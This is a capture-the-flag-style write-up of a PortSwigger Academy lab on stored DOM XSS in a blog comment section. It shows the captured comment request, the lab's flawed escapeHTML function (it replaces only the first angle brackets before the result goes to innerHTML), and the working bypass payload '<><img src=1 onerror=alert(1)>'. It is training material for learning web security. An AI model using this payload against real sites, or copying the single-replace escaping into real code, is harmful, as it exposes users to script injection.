## Lab 13 : Stored DOM XSS

Clicked a blog post and commented on it .

#### 📤 Request
```http
POST /post/comment HTTP/2
Host: 0a830041035b54038094a323000300e3.web-security-academy.net
Cookie: session=REDACTED
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 129
Origin: https://0a830041035b54038094a323000300e3.web-security-academy.net
Referer: https://0a830041035b54038094a323000300e3.web-security-academy.net/post?postId=5
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

csrf=0qiSUrRXxjZ5zovfWAXqs5ugeYH7vETB&postId=5&comment=very+useful&name=harry&email=harry%40gamil.com&website=http%3A%2F%2Fabc123
```
**This is how it stores:**

<img width="800" height="700" alt="first-comment" src="https://github.com/user-attachments/assets/77923c9d-eb48-4990-a759-45b19d502efb" />

---

**Got the code from here:**
<img width="1920" height="836" alt="js-code" src="https://github.com/user-attachments/assets/5db3fead-1dfd-4cc6-a31f-c18ed5522696" />

Found the vulnerable code . Here it encodes angle brackets and then again decodes it and shows the `<>`.

```js
[...Remaining are omitted...]

function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }

[...Remaining are omitted...]
```

---

Now I tried comment as `<><script>alert(1)</script>` but the payload failed , as `innerHTML` don't parses the `<script>` .

<img width="800" height="700" alt="second-comment" src="https://github.com/user-attachments/assets/ebcaf1cd-3d6c-40f1-91c6-95298e409659" />

### THE VULNERABLE CODE
```js
function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();

    function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }

    function displayComments(comments) {
        let userComments = document.getElementById("user-comments");

        for (let i = 0; i < comments.length; ++i)
        {
            comment = comments[i];
            let commentSection = document.createElement("section");
            commentSection.setAttribute("class", "comment");

            let firstPElement = document.createElement("p");

            let avatarImgElement = document.createElement("img");
            avatarImgElement.setAttribute("class", "avatar");
            avatarImgElement.setAttribute("src", comment.avatar ? escapeHTML(comment.avatar) : "/resources/images/avatarDefault.svg");

            if (comment.author) {
                if (comment.website) {
                    let websiteElement = document.createElement("a");
                    websiteElement.setAttribute("id", "author");
                    websiteElement.setAttribute("href", comment.website);
                    firstPElement.appendChild(websiteElement)
                }

                let newInnerHtml = firstPElement.innerHTML + escapeHTML(comment.author)
                firstPElement.innerHTML = newInnerHtml
            }

            if (comment.date) {
                let dateObj = new Date(comment.date)
                let month = '' + (dateObj.getMonth() + 1);
                let day = '' + dateObj.getDate();
                let year = dateObj.getFullYear();

                if (month.length < 2)
                    month = '0' + month;
                if (day.length < 2)
                    day = '0' + day;

                dateStr = [day, month, year].join('-');

                let newInnerHtml = firstPElement.innerHTML + " | " + dateStr
                firstPElement.innerHTML = newInnerHtml
            }

            firstPElement.appendChild(avatarImgElement);

            commentSection.appendChild(firstPElement);

            if (comment.body) {
                let commentBodyPElement = document.createElement("p");
                commentBodyPElement.innerHTML = escapeHTML(comment.body);

                commentSection.appendChild(commentBodyPElement);
            }
            commentSection.appendChild(document.createElement("p"));

            userComments.appendChild(commentSection);
        }
    }
};
```

- By AI , I found how to actually exploit and how it's working.
- `<><img src=1 onerror=alert(1)>` is the payload . 
- Unlike `<script>`, an `<img>` tag's `onerror` handler does fire when inserted via `innerHTML` (the browser tries to load `src=1`, fails, and fires the handler).

After posting , click `Back to blog` , then the XSS alert will show and lab will be solved. 
